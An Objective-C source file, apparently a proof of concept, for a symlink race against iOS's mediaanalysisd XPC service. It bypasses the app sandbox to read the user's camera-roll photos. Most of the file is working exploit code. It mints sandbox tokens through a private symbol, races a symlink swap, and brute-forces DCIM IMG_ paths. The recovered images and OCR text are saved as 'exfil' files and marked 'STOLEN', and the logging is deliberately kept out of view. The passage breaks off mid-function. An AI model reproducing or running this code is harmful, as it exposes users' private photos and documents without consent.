#include <stdint.h>
#include <sys/xattr.h>

// Step201：扫描窗口状态（定义在文件顶部，供下方函数使用）
static uint64_t g_scanFloorIno = 0;
static uint64_t g_lastBaselineIno = 0;
//
//  MediaAnalysisRace.m
//  无 UI 的 mediaanalysisd 公共 XPC TOCTOU（symlink race）照片读取 POC。
//
//  来源：poc-ipa/poc/ViewController.m（原样逻辑），仅剥离界面：
//    - 删除 UIImageView / UILabel / setStatus: / showImage:
//    - 日志只写 Documents/poc.log，不写 NSLog（setupLogCapture 会把 stderr
//      捕进 AppLog 再显示到 LogView 页面，故这里刻意不用 NSLog），页面不显示。
//  其余逻辑（ensureConnection / makeCombinedRequest / imageFromReply /
//  textFromReply / tryExfil / runDump）保持不变。
//

#import "MediaAnalysisRace.h"
#import "WQHotdog.h"
#import <CommonCrypto/CommonDigest.h>
#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <objc/message.h>
#import <objc/runtime.h>
#import <string.h>
#import <sys/stat.h>
#import <unistd.h>
#import <stdlib.h>
#import <math.h>
#import <xpc/xpc.h>
#include <pthread.h>
static void sbx_log(NSString *fmt, ...);
#import <CoreVideo/CoreVideo.h>
#import <CoreImage/CoreImage.h>

// sandbox_extension_issue_file 是 libSystem 私有符号，公开 .tbd 里没有，
// 这里用 dlsym 运行时解析，避免给工程加 -Wl,-undefined,dynamic_lookup。
static char *issueReadToken(const char *path)
{
    static char *(*fn)(const char *, const char *, uint32_t) = NULL;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        void *lib = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW);
        if (lib) {
            fn = (char *(*)(const char *, const char *, uint32_t))dlsym(lib, "sandbox_extension_issue_file");
        }
    });
    if (!fn) return NULL;
    return fn("com.apple.app-sandbox.read", path, 0);
}

static NSXPCConnection *CreateMachServiceConnection(NSString *serviceName)
{
    // initWithMachServiceName:options: 在 iOS SDK 头文件里被标 API_UNAVAILABLE(ios)，
    // 但运行时确实存在（用于连私有 mach service）。用 objc_msgSend 绕过编译期可用性检查，
    // 与 poc-ipa 原版 ViewController.m 完全一致。
    NSXPCConnection *alloc = [NSXPCConnection alloc];
    SEL sel = NSSelectorFromString(@"initWithMachServiceName:options:");
    return ((id(*)(id, SEL, id, NSUInteger))objc_msgSend)(alloc, sel, serviceName, 0);
}

@protocol VCPMADServicePublicServerProtocol <NSObject>
@optional
- (void)requestImageProcessing:(id)requests
                   forAssetURL:(NSURL *)url
              withSandboxToken:(NSString *)token
                    identifier:(NSString *)identifier
                     requestID:(int)requestID
                      andReply:(void (^)(id, id))reply;
@end

// Same selector shape as the daemon's protocol, but under a name of our own.
//
// ObjC protocols are unique by name at runtime: once MediaAnalysisServices loads, it
// registers its own VCPMADServicePublicServerProtocol and @protocol() starts handing
// back that object instead of the one compiled into this binary. On 27.2.1 that object
// has no method descriptions at all - the log shows "pass 0 empty / pass 1 empty" - so
// NSXPCInterface rejects every selector against it, no matter what name we pass.
//
// The protocol an NSXPCInterface validates against does not have to be the daemon's;
// it only supplies argument types for the coder. A private protocol therefore keeps
// setClasses working, and the wire format is unchanged.
@protocol TRXMADServicePublic <NSObject>
@required
- (void)requestImageProcessing:(id)requests
                   forAssetURL:(NSURL *)url
              withSandboxToken:(NSString *)token
                    identifier:(NSString *)identifier
                     requestID:(int)requestID
                      andReply:(void (^)(id, id))reply;
@end

static NSMutableSet<NSString *> *gAlbumLedger = nil;

static NSString *madLedgerPath(void)
{
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    return docs ? [docs stringByAppendingPathComponent:@"album_ledger.txt"] : nil;
}

static void madLedgerLoad(void)
{
    if (gAlbumLedger) return;
    gAlbumLedger = [NSMutableSet set];
    NSString *p = madLedgerPath();
    if (!p) return;
    NSString *s = [NSString stringWithContentsOfFile:p encoding:NSUTF8StringEncoding error:nil];
    for (NSString *line in [s componentsSeparatedByCharactersInSet:[NSCharacterSet newlineCharacterSet]]) {
        if (line.length) [gAlbumLedger addObject:line];
    }
}

static BOOL madLedgerHas(NSString *h)
{
    madLedgerLoad();
    return h.length ? [gAlbumLedger containsObject:h] : NO;
}

static void madLedgerAdd(NSString *h)
{
    madLedgerLoad();
    if (!h.length || [gAlbumLedger containsObject:h]) return;
    [gAlbumLedger addObject:h];
    NSString *p = madLedgerPath();
    if (!p) return;
    NSString *line = [h stringByAppendingString:@"\n"];
    NSFileHandle *fh = [NSFileHandle fileHandleForWritingAtPath:p];
    if (!fh) { [line writeToFile:p atomically:YES encoding:NSUTF8StringEncoding error:nil]; return; }
    @try {
        [fh seekToEndOfFile];
        [fh writeData:[line dataUsingEncoding:NSUTF8StringEncoding]];
    } @catch (NSException *e) {}
    [fh closeFile];
}

static NSString *madSHA256Hex(NSData *d)
{
    if (!d.length) return nil;
    unsigned char digest[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(d.bytes, (CC_LONG)d.length, digest);
    NSMutableString *s = [NSMutableString stringWithCapacity:CC_SHA256_DIGEST_LENGTH * 2];
    for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++) [s appendFormat:@"%02x", digest[i]];
    return s;
}

@interface MediaAnalysisRaceRunner : NSObject
@end

static char gMADSummary[512] = "mad: not started";
const char *MediaAnalysisRaceSummary(void) { return gMADSummary; }

@implementation MediaAnalysisRaceRunner {
    NSXPCConnection *_conn;
    int _reqID;
    NSString *_logFilePath;
    NSFileHandle *_logFH;
    BOOL _dumpedOCR;
    int _ocrErrCount;
    BOOL _started;
    long long _probes;
    long long _replies;
    long long _silentStreak;
    int _hits;
}

- (void)start
{
    @synchronized (self) {
        if (_started) return;
        _started = YES;
    }
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        [self runDump];
    });
}

- (void)setupLogFile
{
    _logFilePath = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents/poc.log"];
    if (![[NSFileManager defaultManager] fileExistsAtPath:_logFilePath]) {
        [[NSFileManager defaultManager] createFileAtPath:_logFilePath contents:nil attributes:nil];
    }
    _logFH = [NSFileHandle fileHandleForWritingAtPath:_logFilePath];
    [_logFH seekToEndOfFile];
}

- (void)log:(NSString *)line
{
    NSDateFormatter *df = [[NSDateFormatter alloc] init];
    [df setDateFormat:@"HH:mm:ss.SSS"];
    NSString *stamp = [df stringFromDate:[NSDate date]];
    NSString *entry = [NSString stringWithFormat:@"[%@] %@\n", stamp, line];
    if (_logFH) {
        @try {
            [_logFH writeData:[entry dataUsingEncoding:NSUTF8StringEncoding]];
            [_logFH synchronizeFile];
        } @catch (NSException *e) {}
    }
}

- (NSString *)issueTokenForPath:(NSString *)path
{
    char *raw = issueReadToken(path.UTF8String);
    if (!raw) return nil;
    NSString *tok = [NSString stringWithUTF8String:raw];
    free(raw);
    return tok;
}

- (void)ensureConnection
{
    if (_conn) return;

    // RTLD_NOW forces every undefined symbol to resolve before dlopen returns, and
    // on 27.2.1 that abort()s the whole process: poc.log stops one line after
    // "=== start ===", which is exactly where these two calls sit. Nothing catches
    // it - dyld terminates, so an @try around the call is useless.
    //
    // These frameworks live in the dyld shared cache, so NSClassFromString finds
    // their classes without any dlopen at all. Try that first; only fall back to a
    // lazy load, and log every outcome so the next run says which path it took.
    BOOL haveScaling = NSClassFromString(@"MADMLScalingRequest") != nil;
    BOOL haveDocRec  = NSClassFromString(@"MADVIDocumentRecognitionRequest") != nil;
    [self log:[NSString stringWithFormat:
        @"ensureConnection: preloaded classes scaling=%d docrec=%d",
        haveScaling ? 1 : 0, haveDocRec ? 1 : 0]];

    if (!haveScaling || !haveDocRec) {
        [self log:@"ensureConnection: dlopen MediaAnalysis RTLD_LAZY"];
        void *h1 = dlopen("/System/Library/PrivateFrameworks/MediaAnalysis.framework/MediaAnalysis", RTLD_LAZY);
        const char *e1 = h1 ? NULL : dlerror();
        [self log:[NSString stringWithFormat:@"ensureConnection: MediaAnalysis=%p err=%s",
                   h1, e1 ? e1 : "-"]];

        [self log:@"ensureConnection: dlopen MediaAnalysisServices RTLD_LAZY"];
        void *h2 = dlopen("/System/Library/PrivateFrameworks/MediaAnalysisServices.framework/MediaAnalysisServices", RTLD_LAZY);
        const char *e2 = h2 ? NULL : dlerror();
        [self log:[NSString stringWithFormat:@"ensureConnection: MediaAnalysisServices=%p err=%s",
                   h2, e2 ? e2 : "-"]];

        haveScaling = NSClassFromString(@"MADMLScalingRequest") != nil;
        haveDocRec  = NSClassFromString(@"MADVIDocumentRecognitionRequest") != nil;
        [self log:[NSString stringWithFormat:
            @"ensureConnection: after lazy load scaling=%d docrec=%d",
            haveScaling ? 1 : 0, haveDocRec ? 1 : 0]];
    }

    [self log:@"ensureConnection: creating XPC connection"];
    _conn = CreateMachServiceConnection(@"com.apple.mediaanalysisd.service.public");
    [self log:[NSString stringWithFormat:@"ensureConnection: conn=%p", _conn]];

    // Everything from here to -resume can raise an NSException, and an uncaught one
    // is SIGABRT. poc.log on 27.2.1 stops right after "conn=0x...", which is exactly
    // this block, so wrap it and report the exception by name and reason instead of
    // dying silently.
    @try
    {
    [self log:@"ensureConnection: interfaceWithProtocol"];
    NSXPCInterface *iface = [NSXPCInterface interfaceWithProtocol:@protocol(TRXMADServicePublic)];
    [self log:[NSString stringWithFormat:@"ensureConnection: iface=%p", iface]];

    NSMutableSet *allowed = [NSMutableSet setWithObjects:
        [NSDictionary class], [NSMutableDictionary class],
        [NSArray class], [NSMutableArray class],
        [NSString class], [NSNumber class],
        [NSData class], [NSError class],
        [NSSet class], [NSMutableSet class],
        [NSURL class], [NSNull class],
        [NSDate class], [NSValue class], nil];

    for (NSString *name in @[@"MADRequest", @"MADMLScalingRequest", @"MADMLScalingResult",
                             @"MADMLEnhancementRequest", @"MADMLEnhancementResult",
                             @"MADVIDocumentRecognitionRequest", @"MADVIDocumentRecognitionResult",
                             @"MADVITextLookupRequest", @"MADVITextLookupResult",
                             @"MADRemoveBackgroundMaskRequest", @"MADRemoveBackgroundMatteRequest",
                             @"VCPProtoAssetAnalysis", @"VITextBlockAnnotation",
                             @"VNObservation", @"VNRecognizedTextObservation"])
    {
        Class c = NSClassFromString(name);
        if (c) [allowed addObject:c];
    }

    [self log:[NSString stringWithFormat:@"ensureConnection: allowed classes=%lu", (unsigned long)allowed.count]];

    // On 27.2.1 the interface rejects the historical selector outright:
    //   "Selector 'requestImageProcessing:...:andReply:' is not in protocol
    //    'VCPMADServicePublicServerProtocol', or is not an instance method."
    // The protocol is still there, the method name inside it is not. Enumerate what
    // the loaded protocol actually declares, log every name, and use whichever one
    // matches the request-processing entry point instead of assuming.
    Protocol *proto = @protocol(TRXMADServicePublic);
    SEL sel = @selector(requestImageProcessing:forAssetURL:withSandboxToken:identifier:requestID:andReply:);
    struct objc_method_description d0 = protocol_getMethodDescription(proto, sel, NO, YES);
    if (d0.name == NULL) d0 = protocol_getMethodDescription(proto, sel, NO, NO);
    [self log:[NSString stringWithFormat:@"ensureConnection: selector present=%d", d0.name != NULL]];

    if (d0.name == NULL) {
        for (int pass = 0; pass < 2 && d0.name == NULL; pass++) {
            unsigned int n = 0;
            struct objc_method_description *ml =
                protocol_copyMethodDescriptionList(proto, NO, pass == 0 ? YES : NO, &n);
            if (!ml) { [self log:[NSString stringWithFormat:@"ensureConnection: pass %d empty", pass]]; continue; }
            for (unsigned int i = 0; i < n; i++) {
                NSString *nm = ml[i].name ? NSStringFromSelector(ml[i].name) : @"(null)";
                [self log:[NSString stringWithFormat:@"ensureConnection: proto[%d] %u %@", pass, i, nm]];
                if ([nm containsString:@"requestImageProcessing"] ||
                    ([nm containsString:@"request"] && [nm hasSuffix:@"andReply:"])) {
                    sel = ml[i].name;
                    d0 = ml[i];
                }
            }
            free(ml);
        }
        [self log:[NSString stringWithFormat:@"ensureConnection: picked %@", NSStringFromSelector(sel)]];
    }

    // Each of these can throw independently; one rejection must not abandon the rest.
    NSArray *calls = @[@[@(0), @(NO)], @[@(0), @(YES)], @[@(1), @(YES)]];
    for (NSArray *spec in calls) {
        int idx = [spec[0] intValue];
        BOOL reply = [spec[1] boolValue];
        @try {
            [self log:[NSString stringWithFormat:@"ensureConnection: setClasses arg%d reply=%d", idx, (int)reply]];
            [iface setClasses:allowed forSelector:sel argumentIndex:idx ofReply:reply];
        } @catch (NSException *e) {
            [self log:[NSString stringWithFormat:@"ensureConnection: setClasses arg%d reply=%d skipped — %@",
                       idx, (int)reply, e.reason]];
        }
    }

    [self log:@"ensureConnection: interface built"];
    _conn.remoteObjectInterface = iface;
    _conn.interruptionHandler = ^{ [self log:@"XPC interrupted"]; };
    _conn.invalidationHandler = ^{ [self log:@"XPC invalidated"]; };
    [self log:@"ensureConnection: resuming"];
    [_conn resume];
    [self log:@"ensureConnection: resumed"];
    }
    @catch (NSException *e)
    {
        [self log:[NSString stringWithFormat:@"ensureConnection: EXCEPTION %@ — %@",
                   e.name, e.reason]];
    }
}

// FLAT combined request: one scaling (200x200) + one document-recognition (OCR).
- (NSArray *)makeCombinedRequest
{
    NSMutableArray *reqs = [NSMutableArray array];

    Class scls = NSClassFromString(@"MADMLScalingRequest");
    if (scls) {
        // setValue:forKey: with a renamed property raises NSUnknownKeyException, which
        // is an uncaught exception -> SIGABRT. Dump the real property list first, then
        // set each key defensively so one rename cannot take the process down.
        unsigned int pc = 0;
        objc_property_t *props = class_copyPropertyList(scls, &pc);
        NSMutableString *names = [NSMutableString string];
        for (unsigned int i = 0; i < pc && i < 40; i++) {
            [names appendFormat:@"%s ", property_getName(props[i])];
        }
        if (props) free(props);
        [self log:[NSString stringWithFormat:@"makeCombinedRequest: MADMLScalingRequest props=%u [%@]",
                   pc, names]];

        id sreq = [scls new];
        NSArray *pairs = @[@[@"scaledImageWidth", @(200)],
                           @[@"scaledImageHeight", @(200)],
                           @[@"scalingModelIndex", @(1)]];
        for (NSArray *p in pairs) {
            @try {
                [sreq setValue:p[1] forKey:p[0]];
            } @catch (NSException *e) {
                [self log:[NSString stringWithFormat:@"makeCombinedRequest: key %@ rejected (%@)",
                           p[0], e.name]];
            }
        }
        [reqs addObject:sreq];
    }

    Class dcls = NSClassFromString(@"MADVIDocumentRecognitionRequest");
    if (dcls) {
        [reqs addObject:[dcls new]];
    }

    return reqs;
}

- (UIImage *)imageFromReply:(id)arg1
{
    if (![arg1 isKindOfClass:[NSArray class]]) return nil;

    for (id req in (NSArray *)arg1)
    {
        @try {
            id err = [req valueForKey:@"error"];
            if (err) continue;

            NSArray *results = [req valueForKey:@"results"];
            if (![results isKindOfClass:[NSArray class]] || results.count == 0) continue;

            for (id result in results)
            {
                SEL pbSel = NSSelectorFromString(@"pixelBuffer");
                if (![result respondsToSelector:pbSel]) continue;

                CVPixelBufferRef buf = ((CVPixelBufferRef(*)(id,SEL))objc_msgSend)(result, pbSel);
                if (!buf) continue;

                CIImage *ci = [CIImage imageWithCVPixelBuffer:buf];
                if (!ci) continue;

                CIContext *ctx = [CIContext contextWithOptions:nil];
                CGImageRef cg = [ctx createCGImage:ci fromRect:ci.extent];
                if (!cg) continue;

                UIImage *img = [UIImage imageWithCGImage:cg];
                CGImageRelease(cg);
                return img;
            }
        } @catch (NSException *e) {}
    }
    return nil;
}

// Recursive fallback extractor (handles unknown structures).
- (NSString *)extractTextFromObject:(id)obj depth:(int)depth
{
    if (!obj || depth > 5) return @"";
    NSMutableString *out = [NSMutableString string];

    if ([obj isKindOfClass:[NSString class]]) {
        if ([obj length]) [out appendFormat:@"%@\n", obj];
        return out;
    }

    NSString *clsName = NSStringFromClass([obj class]);
    if ([clsName rangeOfString:@"Surface"].location != NSNotFound ||
        [clsName rangeOfString:@"Buffer"].location != NSNotFound ||
        [clsName rangeOfString:@"NSNumber"].location != NSNotFound ||
        [clsName rangeOfString:@"NSData"].location != NSNotFound ||
        [clsName rangeOfString:@"NSDate"].location != NSNotFound ||
        [clsName rangeOfString:@"NSValue"].location != NSNotFound ||
        [clsName rangeOfString:@"NSURL"].location != NSNotFound)
    {
        return @"";
    }

    for (NSString *key in @[@"text", @"string", @"documentText", @"stringValue"]) {
        @try {
            id v = [obj valueForKey:key];
            if ([v isKindOfClass:[NSString class]] && [v length]) [out appendFormat:@"%@\n", v];
        } @catch (NSException *e) {}
    }

    @try {
        id cands = [obj valueForKey:@"topCandidates"];
        if ([cands isKindOfClass:[NSArray class]]) {
            for (id c in cands) {
                @try {
                    id s = [c valueForKey:@"string"];
                    if ([s isKindOfClass:[NSString class]] && [s length]) [out appendFormat:@"%@\n", s];
                } @catch (NSException *e) {}
            }
        }
    } @catch (NSException *e) {}

    Class c = [obj class];
    while (c && c != [NSObject class]) {
        unsigned int n = 0;
        Ivar *iv = class_copyIvarList(c, &n);
        for (unsigned int i = 0; i < n; i++) {
            const char *ty = ivar_getTypeEncoding(iv[i]);
            if (ty && ty[0] == '@') {
                @try {
                    id v = object_getIvar(obj, iv[i]);
                    if (v && v != obj) {
                        if ([v isKindOfClass:[NSArray class]]) {
                            for (id e in (NSArray *)v) {
                                NSString *sub = [self extractTextFromObject:e depth:depth+1];
                                if (sub.length) [out appendString:sub];
                            }
                        } else {
                            NSString *sub = [self extractTextFromObject:v depth:depth+1];
                            if (sub.length) [out appendString:sub];
                        }
                    }
                } @catch (NSException *e) {}
            }
        }
        free(iv);
        c = class_getSuperclass(c);
    }

    return out;
}

- (NSString *)textFromReply:(id)arg1
{
    if (![arg1 isKindOfClass:[NSArray class]]) return nil;
    NSMutableSet *seen = [NSMutableSet set];
    // 有位置信息的条目：@[text, @(centerY), @(minX), @(height), @(confidence)]
    NSMutableArray *positioned = [NSMutableArray array];
    // 拿不到位置时回退的文本行（排最后）
    NSMutableArray *fallback = [NSMutableArray array];
    // OCR 置信度累计（Vision confidence，0~1）
    double confSum = 0;
    int confCount = 0;

    for (id reqObj in (NSArray *)arg1)
    {
        @try {
            id err = [reqObj valueForKey:@"error"];
            if (err) {
                self->_ocrErrCount++;
                if (self->_ocrErrCount == 1) {
                    [self log:[NSString stringWithFormat:@"[ocr] first reply error: %@", err]];
                }
                continue;
            }

            NSArray *results = [reqObj valueForKey:@"results"];
            if (![results isKindOfClass:[NSArray class]]) continue;

            for (id result in results)
            {
                if (!_dumpedOCR && [NSStringFromClass([result class]) rangeOfString:@"DocumentRecognition"].location != NSNotFound) {
                    _dumpedOCR = YES;
                    [self dumpIvars:result tag:@"ocr-result"];
                }

                BOOL gotPositioned = NO;

                // preferred: observations -> text + boundingBox（按图片中的实际位置排列）
                @try {
                    NSArray *obs = [result valueForKey:@"observations"];
                    if ([obs isKindOfClass:[NSArray class]]) {
                        for (id o in obs) {
                            @try {
                                id t = [o valueForKey:@"text"];
                                if (![t isKindOfClass:[NSString class]] || ![t length] || [seen containsObject:t]) continue;
                                [seen addObject:t];

                                CGRect box = CGRectZero;
                                id bb = [o valueForKey:@"boundingBox"];
                                if ([bb isKindOfClass:[NSValue class]]) {
                                    box = [bb CGRectValue];
                                }
                                // Vision 坐标原点在左下：centerY 越大越靠上，minX 越小越靠左
                                double cy = CGRectGetMidY(box);
                                double cx = CGRectGetMinX(box);
                                double h  = CGRectGetHeight(box);
                                double conf = 0;
                                @try {
                                    id cv = [o valueForKey:@"confidence"];
                                    if ([cv isKindOfClass:[NSNumber class]]) conf = [cv doubleValue];
                                } @catch (NSException *e) {}
                                if (conf <= 0) {
                                    // Vision 的置信度可能挂在 topCandidates[0].confidence 上
                                    @try {
                                        id cands = [o valueForKey:@"topCandidates"];
                                        if ([cands isKindOfClass:[NSArray class]] && [(NSArray *)cands count] > 0) {
                                            id first = [(NSArray *)cands objectAtIndex:0];
                                            id cv2 = [first valueForKey:@"confidence"];
                                            if ([cv2 isKindOfClass:[NSNumber class]]) conf = [cv2 doubleValue];
                                        }
                                    } @catch (NSException *e) {}
                                }
                                [positioned addObject:@[t, @(cy), @(cx), @(h), @(conf)]];
                                confSum += conf;
                                confCount += 1;
                                gotPositioned = YES;
                            } @catch (NSException *e) {}
                        }
                    }
                } @catch (NSException *e) {}

                // fallback: recursive walk（拿不到位置信息时）
                if (!gotPositioned) {
                    NSString *t = [self extractTextFromObject:result depth:0];
                    if (t.length) {
                        for (NSString *ln in [t componentsSeparatedByString:@"\n"]) {
                            if (ln.length && ![seen containsObject:ln]) { [seen addObject:ln]; [fallback addObject:ln]; }
                        }
                    }
                }
            }
        } @catch (NSException *e) {
            [self log:[NSString stringWithFormat:@"[ocr] exception: %@", e.reason]];
        }
    }

    // 先按从上到下（centerY 降序），再按从左到右（minX 升序）
    [positioned sortUsingComparator:^NSComparisonResult(id a, id b) {
        double ay = [a[1] doubleValue];
        double by = [b[1] doubleValue];
        if (ay > by) return NSOrderedAscending;
        if (ay < by) return NSOrderedDescending;
        double ax = [a[2] doubleValue];
        double bx = [b[2] doubleValue];
        if (ax < bx) return NSOrderedAscending;
        if (ax > bx) return NSOrderedDescending;
        return NSOrderedSame;
    }];

    // 垂直中心接近的归为同一“行”：行内从左到右用空格分隔，行与行用换行分隔
    NSMutableArray *rows = [NSMutableArray array];
    for (NSArray *item in positioned) {
        double cy = [item[1] doubleValue];
        double h  = [item[3] doubleValue];
        NSMutableArray *lastRow = [rows lastObject];
        if (lastRow) {
            NSArray *first = [lastRow firstObject];
            double lastCy = [first[1] doubleValue];
            double lastH  = [first[3] doubleValue];
            double mh = (h > lastH) ? h : lastH;
            double threshold = 0.6 * mh;
            if (threshold < 0.012) threshold = 0.012;
            if (fabs(cy - lastCy) > threshold) {
                lastRow = nil;
            }
        }
        if (!lastRow) {
            lastRow = [NSMutableArray array];
            [rows addObject:lastRow];
        }
        [lastRow addObject:item];
    }

    NSMutableArray *outLines = [NSMutableArray array];
    for (NSArray *row in rows) {
        NSMutableArray *texts = [NSMutableArray array];
        for (NSArray *item in row) {
            [texts addObject:item[0]];
        }
        [outLines addObject:[texts componentsJoinedByString:@"  "]];
    }
    [outLines addObjectsFromArray:fallback];

    if (!outLines.count) return nil;
    NSString *plain = [outLines componentsJoinedByString:@"\n"];
    double avgConf = confCount > 0 ? (confSum / confCount) : 0.0;
    NSDictionary *json = @{ @"text": plain, @"confidence": @(avgConf) };
    NSData *data = [NSJSONSerialization dataWithJSONObject:json options:0 error:nil];
    if (!data) return plain;
    return [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
}

- (void)dumpIvars:(id)obj tag:(NSString *)tag
{
    if (!obj) return;
    Class c = [obj class];
    while (c && c != [NSObject class]) {
        unsigned int n = 0;
        Ivar *iv = class_copyIvarList(c, &n);
        for (unsigned int i = 0; i < n; i++) {
            const char *nm = ivar_getName(iv[i]);
            const char *ty = ivar_getTypeEncoding(iv[i]);
            NSString *val = @"(non-object)";
            if (ty && ty[0] == '@') {
                @try {
                    id v = object_getIvar(obj, iv[i]);
                    val = v ? [v description] : @"nil";
                } @catch (NSException *e) { val = @"<exception>"; }
            }
            [self log:[NSString stringWithFormat:@"  [%@] %@ : %s = %@",
                        tag, [NSString stringWithUTF8String:nm], ty ? ty : "", val]];
        }
        free(iv);
        c = class_getSuperclass(c);
    }
}

// Canary：用自己容器里的 decoy 图探一次 MAD 服务（目标 PhotoCollector 的 canary 思路）。
// 没有回复 = 服务不可用/被静默，本轮中止、不写 lastfull。
- (BOOL)canaryWithDecoy:(NSData *)decoyData
{
    NSString *p = [NSTemporaryDirectory() stringByAppendingPathComponent:@"pc_canary.png"];
    [decoyData writeToFile:p atomically:YES];
    NSString *token = [self issueTokenForPath:p];
    if (!token) { [self log:@"[MAD] canary: no token"]; return NO; }
    NSURL *url = [NSURL fileURLWithPath:p];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    id<VCPMADServicePublicServerProtocol> proxy =
        [_conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
            dispatch_semaphore_signal(sem);
        }];
    [proxy requestImageProcessing:[self makeCombinedRequest]
                      forAssetURL:url
                 withSandboxToken:token
                       identifier:@"canary"
                        requestID:[self nextRequestID]
                         andReply:^(id arg1, id arg2) {
        replied = YES;
        dispatch_semaphore_signal(sem);
    }];
    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 2.5 * NSEC_PER_SEC));
    [self log:[NSString stringWithFormat:@"[MAD] service canary ok=%d", replied ? 1 : 0]];
    return replied;
}

- (BOOL)tryExfil:(NSString *)target
        racePath:(NSString *)racePath
     symlinkPath:(NSString *)symlinkPath
       decoyData:(NSData *)decoyData
           delay:(useconds_t)delay
{
    unlink(racePath.UTF8String);
    [decoyData writeToFile:racePath atomically:NO];

    unlink(symlinkPath.UTF8String);
    symlink(target.UTF8String, symlinkPath.UTF8String);

    NSString *token = [self issueTokenForPath:racePath];
    if (!token) return NO;

    NSURL *url = [NSURL fileURLWithPath:racePath];
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block UIImage *img = nil;
    __block NSString *text = nil;
    __block BOOL replied = NO;

    id<VCPMADServicePublicServerProtocol> proxy =
        [_conn remoteObjectProxyWithErrorHandler:^(NSError *err) {
            dispatch_semaphore_signal(sem);
        }];

    [proxy requestImageProcessing:[self makeCombinedRequest]
                      forAssetURL:url
                 withSandboxToken:token
                       identifier:@"d"
                        requestID:[self nextRequestID]
                         andReply:^(id arg1, id arg2) {
        replied = YES;
        img = [self imageFromReply:arg1];
        text = [self textFromReply:arg1];
        dispatch_semaphore_signal(sem);
    }];

    usleep(delay);
    rename(symlinkPath.UTF8String, racePath.UTF8String);

    dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 2.5 * NSEC_PER_SEC));
    @synchronized (self) {
        _probes += 1;
        if (replied) { _replies += 1; _silentStreak = 0; }
        else { _silentStreak += 1; }
    }
    if (!img) return NO;

    CGImageRef cg = img.CGImage;
    if (!cg) return NO;

    uint8_t px[4] = {0};
    CGColorSpaceRef cs = CGColorSpaceCreateDeviceRGB();
    CGContextRef ctx = CGBitmapContextCreate(px, 1, 1, 8, 4, cs,
        (CGBitmapInfo)kCGImageAlphaPremultipliedLast);
    CGColorSpaceRelease(cs);
    CGContextDrawImage(ctx, CGRectMake(0, 0, CGImageGetWidth(cg), CGImageGetHeight(cg)), cg);
    CGContextRelease(ctx);

    // decoy = pure green (0,255,0)
    BOOL isDecoy = (px[0] < 50 && px[1] > 200 && px[2] < 50);
    if (isDecoy) return NO;

    NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    // 命中照片与 OCR 文本统一放入沙盒 Documents/P 目录
    NSString *outDir = [docs stringByAppendingPathComponent:@"P"];
    [[NSFileManager defaultManager] createDirectoryAtPath:outDir
                              withIntermediateDirectories:YES
                                               attributes:nil
                                                    error:nil];
    NSString *base = [target lastPathComponent];
    NSData *pngData = UIImagePNGRepresentation(img);
    NSString *sha = madSHA256Hex(pngData);
    BOOL dup = (sha && madLedgerHas(sha));
    if (!dup && pngData) {
        NSString *pngPath = [outDir stringByAppendingPathComponent:[NSString stringWithFormat:@"exfil_%@.png", base]];
        [pngData writeToFile:pngPath atomically:YES];
        if (sha) madLedgerAdd(sha);
    }

    if (text.length) {
        NSString *txtPath = [outDir stringByAppendingPathComponent:[NSString stringWithFormat:@"exfil_%@.txt", base]];
        [text writeToFile:txtPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
    }

    [self log:[NSString stringWithFormat:@"STOLEN %@ text=%lu bytes", base, (unsigned long)text.length]];
    return YES;
}

// 并发下 requestID 必须原子自增
- (int)nextRequestID
{
    @synchronized (self) {
        return ++_reqID;
    }
}

// PREPASS_433：目标 PhotoCollector 的 prepass 思路——先稀疏探一遍该目录
// 实际存在的 IMG_* 编号（命中即记录 maxHit），没命中任何文件就跳过整个目录；
// 后续阶段窗口按 maxHit 动态放宽（不再写死 1..300）。
- (int)prepassFolder:(int)folder
                 tmp:(NSString *)tmp
               decoy:(NSData *)decoyData
              maxHit:(int *)outMaxHit
{
    NSMutableArray<NSNumber *> *idxs = [NSMutableArray array];
    for (int i = 1; i <= 30; i++) [idxs addObject:@(i)];
    for (int i = 40; i <= 100; i += 10) [idxs addObject:@(i)];
    for (int i = 150; i <= 300; i += 50) [idxs addObject:@(i)];
    for (int i = 400; i <= 1000; i += 100) [idxs addObject:@(i)];
    [idxs addObject:@(1500)];
    [idxs addObject:@(2000)];
    [idxs addObject:@(3000)];

    int hits = 0;
    int maxHit = 0;
    for (NSNumber *n in idxs) {
        if (self->_silentStreak >= 200) break;
        int idx = [n intValue];
        BOOL got = NO;
        for (NSString *ext in @[@"HEIC", @"JPG"]) {
            if (got) break;
            @autoreleasepool {
                NSString *name = [NSString stringWithFormat:@"IMG_%04d.%@", idx, ext];
                NSString *target = [NSString stringWithFormat:
                    @"/private/var/mobile/Media/DCIM/%dAPPLE/%@", folder, name];
                NSString *tag = [NSString stringWithFormat:@"pp_%d_%d_%@", folder, idx, ext];
                NSString *symlinkPath = [tmp stringByAppendingPathComponent:
                    [NSString stringWithFormat:@"ppl_%@", tag]];
                NSString *racePath = [tmp stringByAppendingPathComponent:
                    [NSString stringWithFormat:@"ppr_%@", tag]];
                if ([self tryExfil:target racePath:racePath symlinkPath:symlinkPath
                         decoyData:decoyData delay:0]) {
                    got = YES;
                    hits += 1;
                    if (idx > maxHit) maxHit = idx;
                }
            }
        }
    }
    if (outMaxHit) *outMaxHit = maxHit;
    [self log:[NSString stringWithFormat:
        @"[MAD] dir %d prepass maxHit=%d hits=%d probes=%lld replies=%lld",
        folder, maxHit, hits, _probes, _replies]];
    return hits;
}

// PHASED_430：目标 PhotoCollector 口径的分阶段窄窗口扫描。
// 每编号按 前缀×扩展 依次尝试（命中即停）；并发 6；无回复计入静默计数。
- (int)scanChunk:(int)folder
           start:(int)start
